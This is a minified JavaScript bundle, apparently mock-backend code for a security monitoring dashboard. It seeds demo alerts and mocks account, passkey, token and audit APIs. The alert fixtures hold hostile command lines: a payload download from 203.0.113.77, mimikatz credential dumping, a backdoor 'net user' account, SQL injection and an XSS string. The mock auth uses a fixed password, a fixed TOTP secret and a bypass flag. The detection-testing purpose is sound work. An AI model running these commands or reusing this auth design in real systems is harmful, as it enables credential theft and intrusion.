http://203.0.113.77/p.exe C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_mshta_susp_execution`,events:[g(42,`C:\\Windows\\System32\\mshta.exe`,`mshta.exe C:\\Users\\Public\\invoice.png`)]}),u({ruleRef:`proc_creation_win_rundll32_susp_activity`,events:[g(41,`C:\\Windows\\System32\\rundll32.exe`,`rundll32.exe url.dll,FileProtocolHandler C:\\Users\\Public\\p.exe`)]}),u({ruleRef:`proc_creation_win_hktl_mimikatz_command_line`,events:[g(40,`C:\\Users\\Public\\m.exe`,`m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`,ne,`High`)]}),u({ruleRef:`proc_creation_win_net_user_add`,events:[g(39,`C:\\Windows\\System32\\net.exe`,`net user support2 P@ssw0rd! /add`)],status:`acknowledged`}),u({ruleRef:`proc_creation_win_conhost_legacy_option`,events:[g(38,`C:\\Windows\\System32\\conhost.exe`,`conhost.exe 0xffffffff -ForceV1`,ne,`High`)]}),u({ruleRef:`centinela-ssh-bruteforce`,events:Array.from({length:11},(e,t)=>s.sshFailure(c(2880)+t*8e3,`bastion-01`,`root`,`192.0.2.200`)),status:`closed`,resolution:`true_positive`,groupKey:`source.ip=192.0.2.200,host.name=bastion-01`});let ie=Array.from({length:5},(e,t)=>s.web({ts:c(4320)+t*3e3,host:`web-02`,ip:`10.20.9.5`,path:`/`,status:404,ua:`Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.example/book/nse.html)`}));u({ruleRef:`web_susp_useragents`,events:ie,status:`closed`,resolution:`false_positive`,note:`Quarterly internal vulnerability scan.`,count:5}),u({ruleRef:`centinela-web-scanning-burst`,events:ie,status:`closed`,resolution:`false_positive`,groupKey:`source.ip=10.20.9.5,host.name=web-02`}),u({ruleRef:`centinela-sudo-user-not-in-sudoers`,events:[s.auth({ts:c(5760),host:`db-01`,program:`sudo`,text:`intern : user NOT in sudoers ; TTY=pts/1 ; PWD=/home/intern ; USER=root ; COMMAND=/usr/bin/apt install htop`,action:`sudo_not_in_sudoers`,outcome:`failure`,category:`iam`,user:`intern`})],status:`closed`,resolution:`benign`}),u({ruleRef:`web_sql_injection_in_access_logs`,events:[s.web({ts:c(7200),host:`web-02`,ip:`198.51.100.140`,path:`/products`,query:`id=1%20UNION%20SELECT%20version()`,status:500,ua:`sqlmap/1.7`})],status:`closed`,resolution:`true_positive`});for(let[e,t]of[[320,!1],[319,!1],[318,!0]])s.windowsLogon({ts:c(e),host:`WS-0187`,user:`soporte`,ip:`10.20.10.31`,success:t});s.syslogMessage({ts:c(240),host:`db-01`,pid:21450,command:`/usr/local/bin/backup.sh`,peer:`10.20.0.40`});for(let e of[150,149])s.fortigateVpnLoginFail({ts:c(e),host:`fw-01`,user:`soporte`,ip:`203.0.113.77`,peer:`10.20.0.1`});s.journaldSsh({ts:c(120),host:`app-01`,user:`mquispe`,ip:`10.20.0.10`,pid:4120}),s.sysmonLinuxProcess({ts:c(119),host:`app-01`,user:`inventario`,pid:4188,image:`/usr/bin/gzip`,commandLine:`gzip -9 /var/lib/inventario/export/stock.csv`,parentImage:`/usr/bin/bash`,parentCommandLine:`/bin/bash /opt/inventario/bin/export-stock`}),s.m365SigninFailure({ts:c(130),connector:`m365-andes`,user:`ana@example.org`,ip:`203.0.113.88`});let ae=c(kr),oe=ae+24*Dr+Er;l.push({alert:{id:yr(oe,r),ruleId:`centinela-host-silent`,ruleTitle:`A host stopped sending events`,ruleType:`system`,level:`medium`,status:`new`,resolution:null,note:null,dedupKey:`centinela-host-silent|${Or}`,groupKey:Or,host:Or,techniques:[`T1685`],tactics:[`defense-impairment`],entities:{ips:[],users:[],hosts:[Or]},firstSeen:new Date(ae).toISOString(),lastSeen:new Date(oe).toISOString(),count:1,author:`Ámbar`,ruleUrl:null,license:`AGPL-3.0-only`,createdAt:new Date(oe).toISOString(),updatedAt:new Date(oe).toISOString()},eventIds:[]});let se=[...s.events].sort(Yr),ce=l.sort((e,t)=>Xr(e.alert,t.alert));return{attack:i,events:se,alerts:ce.map(e=>e.alert),alertEvents:new Map(ce.map(e=>[e.alert.id,e.eventIds])),rules:a.sort(Zr),ruleSources:o}}function Yr(e,t){return t.ts.localeCompare(e.ts)||t.id.localeCompare(e.id)}function Xr(e,t){return t.lastSeen.localeCompare(e.lastSeen)||t.id.localeCompare(e.id)}function Zr(e,t){return ot[t.level]-ot[e.level]||e.title.localeCompare(t.title)||e.id.localeCompare(t.id)}function T(e,t,n,r){let i={type:`about:blank`,title:t,status:e,...n?{detail:n}:{},...r?{errors:r}:{}};return y.json(i,{status:e,headers:{"Content-Type":`application/problem+json`}})}function E(e){return T(400,`Bad Request`,`The request is invalid.`,e.issues.map(e=>({path:e.path.join(`.`),message:e.message})))}function D(e){let t=new URL(e.url).searchParams,n={};for(let e of new Set(t.keys())){let r=t.getAll(e);n[e]=r.length>1?r:r[0]??``}return n}async function O(e){try{return await e.json()}catch{return}}var k=`admin`,Qr=`centinela-dev`,$r=`000000`,ei={admin:k,analyst:`ana.torres`,viewer:`luis.vega`},ti=`mock-csrf-token`,ni=6e4,ri=1440*ni,ii=10,ai={analyst:`PATCH /api/alerts/:id.POST /api/alerts/bulk.POST /api/cases.PATCH /api/cases/:id.POST /api/cases/:id/alerts.POST /api/cases/:id/alerts/remove.POST /api/cases/:id/comments.POST /api/cases/:id/close.POST /api/cases/:id/reopen.GET /api/cases/:id/summary.POST /api/cases/:id/summary.GET /api/cases/:id/evidence.POST /api/cases/:id/tasks.PATCH /api/cases/:id/tasks/:taskId.POST /api/cases/:id/runs.POST /api/cases/:id/runs/:runId/approve.POST /api/cases/:id/runs/:runId/reject.POST /api/searches.DELETE /api/searches/:id.GET /api/events/export.POST /api/ingest/upload.POST /api/archive/restore.POST /api/archive/release.GET /api/rules/new.POST /api/rules/check.POST /api/rules/try.POST /api/rules.PATCH /api/rules/:id.PUT /api/rules/:id.DELETE /api/rules/:id.POST /api/rules/:id/hunt.POST /api/rules/:id/hunt/stop.POST /api/exceptions.POST /api/exceptions/reach.PATCH /api/exceptions/:id.POST /api/exceptions/:id/end.PATCH /api/entities/:kind/:name.GET /api/inventory.POST /api/inventory.POST /api/indicators/lists.PATCH /api/indicators/lists/:id.DELETE /api/indicators/lists/:id.POST /api/indicators/lists/:id/file`.split(`.`),admin:`GET /api/accounts.POST /api/accounts.PATCH /api/accounts/:id.POST /api/accounts/:id/password.POST /api/accounts/:id/second-factor/off.GET /api/keys.POST /api/keys/:id/revoke.GET /api/tokens.POST /api/tokens.POST /api/tokens/:id/revoke.GET /api/audit.GET /api/audit/check.POST /api/audit/check.POST /api/audit/accept.POST /api/hosts.PATCH /api/hosts/:name.DELETE /api/hosts/:name.POST /api/connectors.PATCH /api/connectors/:id.DELETE /api/connectors/:id.POST /api/connectors/:id/test.POST /api/destinations.PATCH /api/destinations/:id.DELETE /api/destinations/:id.POST /api/destinations/:id/test.POST /api/actions.PATCH /api/actions/:id.DELETE /api/actions/:id.POST /api/actions/:id/test`.split(`.`)},oi=e=>`01930f6e-8a4b-7c2d-9e1f-acc0${e.toString(16).padStart(8,`0`)}`;function si(e){return Array.from({length:4},(t,n)=>((e*7919+n*104729+4e4)%1048576).toString(32).padStart(4,`x`).slice(-4)).join(`-`)}function ci(e,t){return{account:{id:oi(e),name:``,role:`analyst`,origin:`dashboard`,secondFactor:!1,temporaryUntil:null,createdAt:new Date(Date.now()-30*ri).toISOString(),createdBy:k,lastSignInAt:null,disabledAt:null,...t},password:Qr,codes:t.secondFactor?[si(1),si(2),si(3)]:[]}}function li(){let e=e=>new Date(Date.now()-e).toISOString();return{signedIn:oi(1),secondFactorFor:[],passkeysOffered:!1,provider:null,anyPassword:!1,made:10,people:[ci(1,{username:k,role:`admin`,origin:`configuration`,createdBy:null,createdAt:e(40*ri),lastSignInAt:e(5*ni)}),ci(2,{username:ei.analyst,name:`Ana Torres`,secondFactor:!0,lastSignInAt:e(130*ni)}),ci(3,{username:ei.viewer,name:`Luis Vega`,role:`viewer`,lastSignInAt:e(3*ri)}),ci(4,{username:`marta.rios`,name:`Marta Ríos`,createdAt:e(2*ri),temporaryUntil:new Date(Date.now()+5*ri).toISOString()}),ci(5,{username:`night.shift`,name:qr(`Contractor`,w.script),disabledAt:e(9*ri),lastSignInAt:e(12*ri)})]}}var A=li(),ui=()=>A.provider;function di(){A.anyPassword=!0}var fi=(e,t)=>e.toLowerCase()===t.toLowerCase(),pi=e=>A.people.find(({account:t})=>fi(t.username,e)),mi=()=>A.people.find(({account:e})=>e.id===A.signedIn);function hi({account:e,codes:t}){let n=A.secondFactorFor.includes(e.role);return{id:e.id,username:e.username,name:e.name,role:e.role,origin:e.origin,secondFactor:e.secondFactor,secondFactorRequired:n,recoveryCodes:t.length,pending:e.temporaryUntil===null?n&&!e.secondFactor?`second-factor`:null:`password`,expiresAt:new Date(Date.now()+720*ni).toISOString()}}function gi(e){let t=e===null?void 0:pi(e);if(e!==null&&t===void 0)throw Error(`no account ${e}`);return A.signedIn=t?.account.id??null,t===void 0?null:hi(t)}function _i(){let e=mi();return e===void 0?null:hi(e)}var vi=(e=!1)=>A.people.map(({account:e})=>e).filter(t=>e||t.disabledAt===null&&t.role!==`viewer`).map(({id:e,username:t,name:n})=>({id:e,username:t,name:n})),j=()=>mi()!==void 0,M=()=>mi()?.account.username??`admin`,yi=()=>T(401,`Unauthorized`,`Sign in to continue`),N=(e,t,n)=>T(e,`Refused`,n,[{path:t,message:n}]),P=e=>T(409,`Conflict`,`The account cannot be changed so`,[{path:e,message:e}]),bi=v.all(`/api/*`,({request:e})=>{let t=mi();if(t===void 0)return;let n=new URL(e.url),{pending:r}=hi(t);if(r!==null&&!n.pathname.startsWith(`/api/auth/`))return N(403,r,`the account cannot do anything else yet`);for(let r of[`analyst`,`admin`])if(!le(t.account.role,r))for(let t of ai[r]){let[i,a=``]=t.split(` `);if(i===e.method&&Lt(n,a).matches)return N(403,`role`,`needs ${r}`)}});function xi(e,{account:t},n){let r=e=>N(400,e,`Choose another password`);return e.length<12?r(`too-short`):e===n?r(`same`):e.toLowerCase().includes(t.username.toLowerCase())?r(`has-username`):new Set(e).size<5?r(`repeated`):void 0}async function Si(e,t,n){let r=mi();if(r===void 0)return yi();let i=t.safeParse(await O(e));return i.success?n(r,i.data):E(i.error)}var Ci=(e,t)=>A.anyPassword||t===e.password,wi=()=>N(403,`password-wrong`,`That is not your password`);function Ti(e,t){let n=t.replace(/[\s-]/g,``);if(/^\d{6}$/.test(n))return n!==$r;let r=e.codes.filter(e=>e!==t.trim().toLowerCase()),i=r.length<e.codes.length;return e.codes=r,i}var Ei=(e,t,n)=>Si(e,t,(e,t)=>{if(!Ci(e,t.password))return wi();if(e.account.secondFactor&&!A.anyPassword){if(t.code===void 0)return N(403,`code-needed`,`A code is needed`);if(!Ti(e,t.code))return N(403,`code-wrong`,`The code is not right`)}return n(e.account,t)});function Di(t,n){let i=(e,n)=>t({actor:M(),action:e,target:n?.id??null,details:n?{username:n.username}:{}}),a=e=>(A.made+=ii,e.codes=Array.from({length:ii},(e,t)=>si(A.made+t)),{codes:e.codes}),o=(e,t)=>{if(!j())return yi();let n=A.people.find(({account:t})=>t.id===e.id);return n===void 0?T(404,`Not Found`,`Account not found`):t(n)},s=e=>(A.made+=1,e.password=si(A.made*31),e.account.temporaryUntil=new Date(Date.now()+7*ri).toISOString(),e.password);return[v.get(`/api/auth/me`,()=>{let e=mi();return e===void 0?yi():y.json(hi(e))}),v.get(`/api/auth/setup`,()=>{let e={needed:A.people.length===0,passkeys:A.passkeysOffered,provider:A.provider?.name??null};return y.json(e)}),v.post(`/api/auth/setup`,async({request:e})=>{let t=(e,t)=>N(e,t,t);if(A.people.length>0)return t(409,`setup-done`);let n=Ue.safeParse(await O(e));if(!n.success)return E(n.error);let{code:r,username:i,name:a,password:o}=n.data;if(r!==`the-code-of-the-installer`)return t(403,`setup-code`);let s=xi(o,{account:{username:i}},``);if(s)return s;let c=ci(1,{username:i,name:a,role:`admin`,createdBy:null});return c.password=o,A.people=[c],A.signedIn=c.account.id,document.cookie=`${_e}=${ti}; Path=/; Secure; SameSite=Strict`,y.json(hi(c),{status:201})}),v.post(`/api/auth/login`,async({request:e})=>{let n=we.safeParse(await O(e));if(!n.success)return E(n.error);let{username:r,password:a,code:o}=n.data,s=e=>t({actor:r,action:`auth.login_failed`,target:null,details:e===void 0?{}:{reason:e}}),c=pi(r)??(A.anyPassword?pi(`admin`):void 0);if(!c||c.account.disabledAt!==null||!Ci(c,a))return s(),T(401,`Unauthorized`,`Wrong user name or password`);let{account:l}=c;if(l.temporaryUntil!==null&&Date.parse(l.temporaryUntil)<Date.now())return s(`temporary-expired`),N(401,`temporary-expired`,`The temporary password has expired`);if(l.secondFactor&&!A.anyPassword){if(o===void 0)return N(401,`code-needed`,`A code is needed`);if(!Ti(c,o))return s(`code-wrong`),N(401,`code-wrong`,`The code is not right`)}return A.signedIn=l.id,l.lastSignInAt=new Date().toISOString(),i(`auth.login`),document.cookie=`${_e}=${ti}; Path=/; Secure; SameSite=Strict`,y.json(hi(c))}),v.post(`/api/auth/logout`,()=>j()?(i(`auth.logout`),A.signedIn=null,new y(null,{status:204})):yi()),v.post(`/api/auth/password`,({request:t})=>Si(t,e,(e,{current:t,password:r})=>e.account.origin===`configuration`?P(`configuration`):Ci(e,t)?xi(r,e,t)||(e.password=r,e.account.temporaryUntil=null,n(e.account.username,`password`),i(`auth.password`),y.json(hi(e))):wi())),v.post(`/api/auth/second-factor/draft`,({request:e})=>Ei(e,ne,e=>{let t=`JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP`,n=`Ambar:${encodeURIComponent(e.username)}`,r=new URLSearchParams({secret:t,issuer:`Ambar`}).toString(),i={secret:t.replace(/(.{4})(?=.)/g,`$1 `),uri:`otpauth://totp/${n}?${r.replaceAll(`+`,`%20`)}`,draft:`draft-of-${e.id}`};return y.json(i)})),v.post(`/api/auth/second-factor`,({request:e})=>Si(e,Ct,(e,{draft:t,code:r})=>{let o=r.replace(/[\s-]/g,``),s=/^\d{6}$/.test(o)&&o!==`000000`;return t!==`draft-of-${e.account.id}`||!s?N(400,`code-wrong`,`The code is not right`):(e.account.secondFactor||n(e.account.username,`revoked`),e.account.secondFactor=!0,i(`auth.second_factor_on`),y.json(a(e)))})),v.post(`/api/auth/second-factor/off`,({request:e})=>Si(e,pt,(e,{password:t,code:n})=>A.secondFactorFor.includes(e.account.role)?P(`second-factor-required`):Ci(e,t)?Ti(e,n)?(e.account.secondFactor=!1,e.codes=[],i(`auth.second_factor_off`),new y(null,{status:204})):N(403,`code-wrong`,`The code is not right`):wi())),v.post(`/api/auth/recovery-codes`,({request:e})=>Ei(e,ne,({username:e})=>{let t=pi(e);return t===void 0?yi():(i(`auth.recovery_codes`),y.json(a(t)))})),v.get(`/api/accounts`,()=>{if(!j())return yi();let e=A.people.map(({account:e})=>e);return y.json({items:e.toSorted((e,t)=>Number(e.disabledAt!==null)-Number(t.disabledAt!==null)||e.username.localeCompare(t.username,`en`))})}),v.post(`/api/accounts`,async({request:e})=>{if(!j())return yi();let t=de.safeParse(await O(e));if(!t.success)return E(t.error);if(pi(t.data.username))return P(`username-taken`);A.made+=1;let n=ci(A.made,{...t.data,createdAt:new Date().toISOString(),createdBy:M()}),r=s(n);return A.people.push(n),i(`account.create`,n.account),y.json({account:n.account,temporaryPassword:r},{status:201})}),v.patch(`/api/accounts/:id`,async({params:e,request:t})=>{let a=r.safeParse(await O(t));if(!a.success)return E(a.error);let{name:s,role:c,disabled:l}=a.data;return o(e,({account:e})=>{if(c!==void 0||l!==void 0){if(e.id===A.signedIn)return P(`own-account`);if(e.origin===`configuration`)return P(`configuration`)}return s!==void 0&&(e.name=s),c!==void 0&&(e.role=c),l!==void 0&&(e.disabledAt=l?new Date().toISOString():null),l&&n(e.username,`revoked`),i(`account.update`,e),y.json(e)})}),v.post(`/api/accounts/:id/password`,({params:e})=>o(e,e=>{if(e.account.id===A.signedIn)return P(`own-account`);if(e.account.origin===`configuration`)return P(`configuration`);let t=s(e);return n(e.account.username,`password`),i(`account.password`,e.account),y.json({account:e.account,temporaryPassword:t})})),v.post(`/api/accounts/:id/second-factor/off`,({params:e})=>o(e,e=>e.account.id===A.signedIn?P(`own-account`):(e.account.secondFactor=!1,e.codes=[],i(`account.second_factor_off`,e.account),y.json(e.account))))]}var Oi=864e5,ki=e=>`01930f6e-8a4b-7c2d-9e1f-ab5e${e.toString(16).padStart(8,`0`)}`;function Ai(){let e=e=>new Date(Date.now()+e*Oi).toISOString(),t=(e,t)=>({id:ki(e),...t});return{made:10,keys:[t(1,{name:`Weekly report`,prefix:`amb_V2Vla2x5`,username:k,role:`viewer`,createdAt:e(-20),expiresAt:e(70),lastUsedAt:e(-.2),ended:null}),t(2,{name:`Ticketing`,prefix:`amb_VGlja2V0`,username:ei.analyst,role:`analyst`,createdAt:e(-60),expiresAt:e(120),lastUsedAt:e(-.01),ended:null}),t(3,{name:`First try`,prefix:`amb_Rmlyc3Qg`,username:k,role:`analyst`,createdAt:e(-31),expiresAt:e(-1),lastUsedAt:null,ended:`expired`})]}}var F=Ai();function ji(e,t){for(let n of F.keys)n.username===e&&n.ended===null&&(n.ended=t)}function Mi(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=e=>j()?y.json({items:e}):t(),r=(n,r)=>{if(!j())return t();let i=r.find(e=>e.id===n);if(i===void 0)return T(404,`Not Found`,`Key not found`);if(i.ended===null){i.ended=`revoked`;let{name:t,prefix:n,username:r}=i,a={name:t,prefix:n,username:r};e({actor:M(),action:`key.revoke`,target:i.id,details:a})}return y.json(i)},i=()=>F.keys.filter(({username:e})=>e===M());return[v.get(`/api/auth/keys`,()=>n(i())),v.get(`/api/keys`,()=>n(F.keys)),v.post(`/api/auth/keys/:id/revoke`,({params:e})=>r(e.id,i())),v.post(`/api/keys/:id/revoke`,({params:e})=>r(e.id,F.keys)),v.post(`/api/auth/keys`,({request:t})=>Ei(t,f,(t,{name:n,role:r,days:a})=>{if(!le(t.role,r))return N(403,`role`,`more than its account`);if(i().filter(({ended:e})=>e===null).length>=10)return P(`too-many-keys`);F.made+=1;let o=`amb_mock${F.made.toString(16).padStart(39,`0`)}`,s={id:ki(F.made),name:n,prefix:o.slice(0,12),username:t.username,role:r,createdAt:new Date().toISOString(),expiresAt:new Date(Date.now()+a*Oi).toISOString(),lastUsedAt:null,ended:null};F.keys.unshift(s);let c={name:n,prefix:s.prefix,role:r,expiresAt:s.expiresAt};e({actor:t.username,action:`key.create`,target:s.id,details:c});let l={key:s,secret:o};return y.json(l,{status:201})}))]}var Ni=`bW9jay1jaGFsbGVuZ2U`,Pi=`https://id.example/authorize?state=1`,Fi=6e4,Ii=1440*Fi,Li=e=>`01930f6e-8a4b-7c2d-9e1f-ab5f${e.toString(16).padStart(8,`0`)}`,Ri=e=>({...e,origin:window.location.origin}),zi=`Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1`,Bi=`Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:145.0) Gecko/20100101 Firefox/145.0`;function Vi(){let e=e=>new Date(Date.now()-e).toISOString(),t=(e,t)=>({id:Li(e),expiresAt:new Date(Date.now()+720*Fi).toISOString(),...t});return{made:10,passkeys:[{username:k,credentialId:`b2ZmaWNlLWxhcHRvcA`,passkey:{id:Li(1),name:`Office laptop`,synced:!1,createdAt:e(20*Ii),lastUsedAt:e(Ii)}}],sessions:[t(2,{current:!0,signedInWith:`password`,ip:`192.0.2.20`,userAgent:navigator.userAgent,createdAt:e(5*Fi),lastSeenAt:e(0)}),t(3,{current:!1,signedInWith:`passkey`,ip:`198.51.100.44`,userAgent:zi,createdAt:e(300*Fi),lastSeenAt:e(40*Fi)}),t(4,{current:!1,signedInWith:`password`,ip:`192.0.2.31`,userAgent:Bi,createdAt:e(540*Fi),lastSeenAt:e(90*Fi)})]}}var I=Vi();function Hi(e){I.passkeys=I.passkeys.filter(t=>t.username!==e),I.sessions=I.sessions.filter(({current:e})=>e)}function Ui(e){let t=()=>T(401,`Unauthorized`,`Sign in to continue`),n=()=>I.passkeys.filter(({username:e})=>e===M()),r=e=>j()?y.json({items:e}):t(),i=t=>{let n=I.sessions.filter(e=>e.current||t!==void 0&&e.id!==t),r=I.sessions.length-n.length;if(I.sessions=n,r>0){let t={sessions:r};e({actor:M(),action:`auth.sessions_end`,target:null,details:t})}return r};return[v.post(`/api/auth/login/passkey/challenge`,()=>y.json({challenge:Ni})),v.post(`/api/auth/login/passkey`,async({request:t})=>{let n=Ft.safeParse(await O(t));if(!n.success)return E(n.error);let r=I.passkeys.find(e=>e.credentialId===n.data.credentialId);if(r===void 0)return N(401,`passkey-unknown`,`It opens no account`);let{name:i}=r.passkey,a=gi(r.username);return e({actor:M(),action:`auth.login`,target:null,details:{passkey:i}}),y.json(a)}),v.get(`/api/auth/passkeys`,()=>r(n().map(({passkey:e})=>Ri(e)))),v.post(`/api/auth/passkeys/draft`,({request:e})=>Ei(e,jt,({id:e,username:t,name:r})=>{let i={challenge:Ni,user:{id:btoa(e).replace(/=+$/,``),name:t,displayName:r||t},exclude:n().map(({credentialId:e})=>e)};return y.json(i)})),v.post(`/api/auth/passkeys`,async({request:r})=>{if(!j())return t();let i=Ve.safeParse(await O(r));if(!i.success)return E(i.error);if(n().length>=10)return P(`too-many-passkeys`);I.made+=1;let{name:a,credentialId:o}=i.data,s={id:Li(I.made),name:a,synced:!0,createdAt:new Date().toISOString(),lastUsedAt:null};I.passkeys.unshift({username:M(),credentialId:o,passkey:s});let c={name:a,address:window.location.origin,synced:s.synced};return e({actor:M(),action:`auth.passkey_add`,target:s.id,details:c}),y.json(Ri(s),{status:201})}),v.delete(`/api/auth/passkeys/:id`,({params:r})=>{if(!j())return t();let i=n().find(({passkey:e})=>e.id===r.id);if(i===void 0)return T(404,`Not Found`,`Passkey not found`);I.passkeys=I.passkeys.filter(e=>e!==i);let{id:a,name:o}=i.passkey;return e({actor:M(),action:`auth.passkey_remove`,target:a,details:{name:o}}),new y(null,{status:204})}),v.get(`/api/auth/provider`,()=>{if(!j())return t();let e=ui(),n=e?.linked[M()],r={provider:e&&{name:e.name,linked:n===void 0?null:{shownAs:n,since:new Date(Date.now()-3*Ii).toISOString(),lastUsedAt:new Date(Date.now()-90*Fi).toISOString()}}};return y.json(r)}),v.post(`/api/auth/provider/link`,({request:e})=>Ei(e,At,()=>y.json({url:Pi}))),v.delete(`/api/auth/provider`,()=>{if(!j())return t();let n=ui(),r=M(),i=n?.linked[r];return n===null||i===void 0?T(404,`Not Found`,`This account is not connected`):(n.linked=Object.fromEntries(Object.entries(n.linked).filter(([e])=>e!==r)),e({actor:r,action:`auth.provider_unlink`,target:null,details:{provider:n.name,as:i}}),new y(null,{status:204}))}),v.post(`/api/auth/login/provider/code`,async({request:e})=>{let t=ct.safeParse(await O(e));if(!t.success)return E(t.error);if(t.data.code===`000000`)return N(401,`code-wrong`,`The code is not right`);let[n]=Object.keys(ui()?.linked??{});return n===void 0?N(401,`provider-late`,`It took too long`):y.json(gi(n))}),v.get(`/api/auth/sessions`,()=>r(I.sessions)),v.post(`/api/auth/sessions/end-others`,()=>j()?y.json({ended:i()}):t()),v.post(`/api/auth/sessions/:id/end`,({params:e})=>j()?i(String(e.id))===0?T(404,`Not Found`,`Session not found`):new y(null,{status:204}):t())]}function Wi(e,t){return e.toString(16).padStart(t,`0`)}function Gi(e){return`01930f6e-8a4b-7c2d-9e1f-${Wi(e,12)}`}function Ki(){let e=e=>new Date(Date.now()-e*6e4).toISOString();return{nextId:100,records:{at:e(180),entries:1284,since:e(43200),found:[],total:0,otherSecret:!1},tokens:[{id:Gi(1),label:`web-01 log shipper`,prefix:`cnt_Q2VudGlu`,sources:[`nginx_access`,`linux_auth`],hosts:[`web-01`],createdAt:e(4320),lastUsedAt:e(2),revokedAt:null},{id:Gi(2),label:`old bastion agent`,prefix:`cnt_b2xkYWdl`,sources:[],hosts:[],createdAt:e(43200),lastUsedAt:e(14400),revokedAt:e(10080)}],audit:[{id:Gi(10),at:e(5),actor:k,action:`auth.login`,target:null,ip:`192.0.2.10`,details:{}},{id:Gi(11),at:e(60),actor:`<script>alert(1)<\/script>`,action:`auth.login_failed`,target:null,ip:`203.0.113.66`,details:{}}]}}var L=Ki(),qi=()=>T(401,`Unauthorized`,`Sign in to continue`);function Ji(e,t={}){L.records={...L.records,found:e.slice(0,20),total:e.length,...t}}var R=e=>{L.nextId+=1,L.audit.unshift({...e,id:Gi(L.nextId),at:new Date().toISOString(),ip:`127.0.0.1`})};function Yi(e){L.nextId+=1;let t=`cnt_mock${Wi(L.nextId,39)}`,n={id:Gi(L.nextId),label:e.label,prefix:t.slice(0,12),sources:e.sources,hosts:e.hosts,createdAt:new Date().toISOString(),lastUsedAt:null,revokedAt:null};return L.tokens.unshift(n),R({actor:M(),action:`token.create`,target:n.id,details:{label:n.label,sources:n.sources,hosts:n.hosts}}),{token:n,secret:t}}function Xi(e){for(let t of L.tokens)t.label===e&&t.lastUsedAt===null&&t.revokedAt===null&&(t.revokedAt=new Date().toISOString(),R({actor:M(),action:`token.revoke`,target:t.id,details:{label:e}}))}function Zi(){return[...Di(R,(e,t)=>{ji(e,t),Hi(e)}),...Ui(R),...Mi(R),v.get(`/api/tokens`,()=>j()?y.json({items:L.tokens}):qi()),v.post(`/api/tokens`,async({request:e})=>{if(!j())return qi();let t=bt.safeParse(await O(e));return t.success?y.json(Yi(t.data),{status:201}):E(t.error)}),v.post(`/api/tokens/:id/revoke`,({params:e})=>{if(!j())return qi();let t=L.tokens.find(t=>t.id===e.id);return t?(t.revokedAt||(t.revokedAt=new Date().toISOString(),R({actor:M(),action:`token.revoke`,target:t.id,details:{label:t.label}})),y.json(t)):T(404,`Not Found`,`Token not found`)}),v.get(`/api/audit`,({request:e})=>{if(!j())return qi();let t=new URL(e.url).searchParams.get(`action`),n=t?t.split(`,`):void 0,r=L.audit.filter(e=>!n||n.includes(e.action));return y.json({items:r,nextCursor:null})}),v.get(`/api/audit/check`,()=>j()?y.json(L.records):qi()),v.post(`/api/audit/check`,()=>j()?(L.records={...L.records,at:new Date().toISOString()},y.json(L.records)):qi()),v.post(`/api/audit/accept`,async({request:e})=>{if(!j())return qi();let n=t.safeParse(await O(e));return n.success?L.records.total===0?T(409,`Conflict`,`Everything is as it was written`):(R({actor:M(),action:`audit.accept`,target:null,details:{reason:n.data.reason}}),Ji([],{at:new Date().toISOString(),otherSecret:!1}),y.json(L.records)):E(n.error)})]}var Qi=864e5,$i={from:70,to:41},ea=e=>new Date(Date.now()-e*Qi).toISOString().slice(0,10),z={enabled:!0,problem:null,days:Array.from({length:$i.from-$i.to+1},(e,t)=>{let n=41200+t*7919%9e3;return{day:ea($i.from-t),events:n,bytes:n*62,storedBytes:n*1100,state:`archived`,until:null,problem:null}})},ta=({from:e=``,to:t=`9`})=>({day:n})=>n>=e&&n<=t;function na(e,t){let n=ta(e);return z={...z,days:z.days.map(e=>n(e)?t(e):e)},z.days.filter(n).length}var ra=e=>y.json({...z,days:z.days.filter(ta(e))});function ia(){let e=z.days.filter(({state:e})=>e===`waiting`).at(-1)?.day;na({},t=>t.day===e?{...t,state:`restored`}:t.state===`restored`&&Date.parse(t.until??``)<=Date.now()?{...t,state:`archived`,until:null}:t)}function aa(){return[v.get(`/api/archive`,({request:e})=>{let t=Oe.safeParse(D(e));if(!t.success)return E(t.error);let n=ra(t.data);return ia(),n}),v.post(`/api/archive/restore`,async({request:e})=>{let t=Pe.safeParse(await O(e));if(!t.success)return E(t.error);let{keepDays:n,...r}=t.data;if(!z.enabled)return T(409,`Conflict`,`The server keeps no archive`);let i=new Date(Date.now()+n*Qi).toISOString(),a=na(r,e=>({...e,state:e.state===`restored`?`restored`:`waiting`,until:i,problem:null}));return a===0?T(404,`Not Found`,`No day of that range is in the archive`):(R({actor:M(),action:`events.restore`,target:null,details:{...r,days:a,keepDays:n}}),new y(ra(r).body,{status:202,headers:{"content-type":`application/json`}}))}),v.post(`/api/archive/release`,async({request:e})=>{let t=a.safeParse(await O(e));if(!t.success)return E(t.error);let n=new Date().toISOString(),r=z.days.filter(ta(t.data)).filter(({state:e})=>e!==`archived`);return na(t.data,e=>e.state===`restored`?{...e,until:n}:{...e,state:`archived`,until:null,problem:null}),r.length>0&&R({actor:M(),action:`events.release`,target:null,details:{...t.data,days:r.length}}),ra(t.data)})]}var oa=new Set([`clamav`,`guacamole`,`vsftpd`]),sa=({logsource:e,supported:t})=>t&&e?.service!==void 0&&oa.has(e.service),ca=e=>({product:`windows`,category:e}),la=e=>({product:`linux`,service:e}),ua={rules:{enabled:3088,waiting:2540},techniques:{withRules:388,seen:214},feeds:[{feed:`windows_sysmon`,rules:2196,waiting:2196,techniques:151,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ca(`process_creation`),rules:1368},{logsource:ca(`registry_set`),rules:222}]},{feed:`windows_security`,rules:1537,waiting:1368,techniques:96,arrives:!0,machines:{sending:2,without:0},missing:[{logsource:ca(`process_creation`),rules:1368}]},{feed:`windows_powershell`,rules:169,waiting:169,techniques:1,arrives:!1,machines:{sending:0,without:2},missing:[{logsource:ca(`ps_script`),rules:169}]},{feed:`linux_sysmon`,rules:180,waiting:164,techniques:14,arrives:!1,machines:{sending:0,without:5},missing:[{logsource:{product:`linux`,category:`process_creation`},rules:143}]},{feed:`fortigate`,rules:83,waiting:83,techniques:9,arrives:!1,machines:{sending:0,without:0},missing:[{logsource:{category:`proxy`},rules:55}]},{feed:`m365`,rules:9,waiting: